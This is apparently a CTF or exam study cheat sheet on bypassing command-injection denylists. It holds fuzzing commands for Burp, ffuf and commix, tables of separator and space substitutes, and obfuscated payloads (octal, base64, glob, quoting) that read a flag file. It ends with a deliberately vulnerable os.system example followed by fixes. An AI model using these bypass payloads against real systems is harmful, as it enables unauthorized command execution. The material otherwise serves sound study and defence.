# Command injection — denylist / filter bypass

Denylists are an arms race the defender loses. First learn **exactly** what is filtered: send each
char alone and see if it's stripped, blocked (403/error) or passed.
```bash
python scripts/injection/charfilter_probe.py "$T/label" --data 'sku=A1&text=FUZZ'
```
Standard tools for the same probe:
- **Burp Intruder**: send the request to Intruder, mark the field, payload list
  `wordlists/fuzz/special-chars.txt` (keep "URL-encode these characters" on). Sort by status /
  length: 403 = blocked, a different length = stripped or passed.
- **ffuf** (v2.1+ for `-enc`):
  `ffuf -u "$T/label" -d "sku=A1&text=aFUZZb" -H "Content-Type: application/x-www-form-urlencoded" -w wordlists/fuzz/special-chars.txt -enc FUZZ:urlencode -mc all`
  then look at the page for one char to see if `a;b` came back as `ab` (stripped).
- **commix** with tamper scripts tries the bypasses below by itself:
  `commix -u "$T/label" --data "sku=A1&text=x" -p text --batch --tamper=space2ifs,singlequotes`
  ([tools/commix.md](../tools/commix.md)).

## Separator blocked → use another
| Blocked | Try |
|---|---|
| `;` | `%0a` (newline), `%0d%0a`, `&&`, `\|\|`, `\|`, `&` |
| `; \| &` | newline, `$(...)`, backticks |
| `; \| & $ `` ` `` | **newline** (`inj2`) |
| `; \| & $ ` newline `> <` | **glob** `*` `?` `[...]` (argument-only, `inj8`) |
| space | `${IFS}`, `$IFS$9`, `<` (`cat</flag/flag`), `{cat,/flag/flag}`, `%09` (tab) |
| `/` | `${HOME:0:1}`, `$(printf '\57')`, `cd ..;cd ..;cat flag/flag` |

## Word filter (e.g. `flag` blocked)
```bash
cat /fl''ag/fl""ag         cat /fl\ag/fl\ag          cat /f?ag/f?ag    (glob, needs readable dir)
cat /$(printf '\146\154\141\147')/$(printf '\146\154\141\147')       # octal → "flag"
cat /$(printf %b '\146\154\141\147')/$(printf %b '\146\154\141\147')
cat /$(echo ZmxhZw== | base64 -d)/$(echo ZmxhZw== | base64 -d)
a=fl;b=ag;cat /$a$b/$a$b
cat $(ls /*/f*)                                                    # if listable
```
Glob fails on dirs without read (list) permission (`0711`) — use printf/base64 instead (`inj13`).

## Command name filtered (`cat`, `rm`…)
`c''at`, `c\at`, `$'\x63\x61\x74'`, `/bin/c?t`, `tac`, `head`, `tail`, `less`, `more`, `nl`, `od -c`,
`xxd`, `rev`, `sort`, `grep -r . /flag`, `while read l;do echo $l;done</flag/flag`,
`$(xxd -r -p <<< 636174)`.

## Glob = argument expansion (no metacharacters needed)
If only the *argument* is yours and the program is fixed (`ls -la {p} && cat {p}`):
`/flag/*` → shell expands to `/flag/flag`. Also `-` option injection via filenames → [argument-injection](argument-injection.md).

## Output filtered
Encode it: `cat /flag/flag | base64`, `| xxd -p`, `| rev`, or exfil → [cmdi-blind-oob](cmdi-blind-oob.md).

Seen in: `inj2` (strips `; | & $ \``, newline passes), `inj7` (strips `; | &`, `$()` passes),
`inj8` (blacklist, `/flag/*` glob), `inj13` (word `flag` filtered).

## Why it happens
The developer kept the shell and tried to **block dangerous characters** (a denylist), but the
shell has many separators and expansion syntaxes (`;` `|` `&` newline `$()` backticks `${IFS}`
globbing, quotes inside words). Any one the list forgets still splits the command.
```python
host = re.sub(r"[;|&$`]", "", host)          # newline (%0a) not removed → "127.0.0.1\ncat /flag/flag"
os.system("ping -c 1 " + host)
```

## Fix
```python
subprocess.run(f"ping -c 1 {host}", shell=True)                 # vulnerable: a shell parses host
subprocess.run(["ping", "-c", "1", "--", host], shell=False)    # fixed: host is one argument, no shell
```
- Validate the **shape** with an allowlist (`^[a-zA-Z0-9.-]{1,253}$` for a hostname, an IP parser).
- Better: use a library instead of a program (Python `socket`, `tarfile`, `shutil`).
- Run with least privilege (no access to `/flag`, read-only FS).
- Denylists are the wrong tool: validate against what **is allowed**, not what isn't.

**Explain it (exam)**: "OS command injection (CWE-78) through an incomplete denylist (CWE-184): `;|&$`
are stripped but the newline is not, and the shell treats it as a command separator. Fix: no shell
+ allowlist validation."
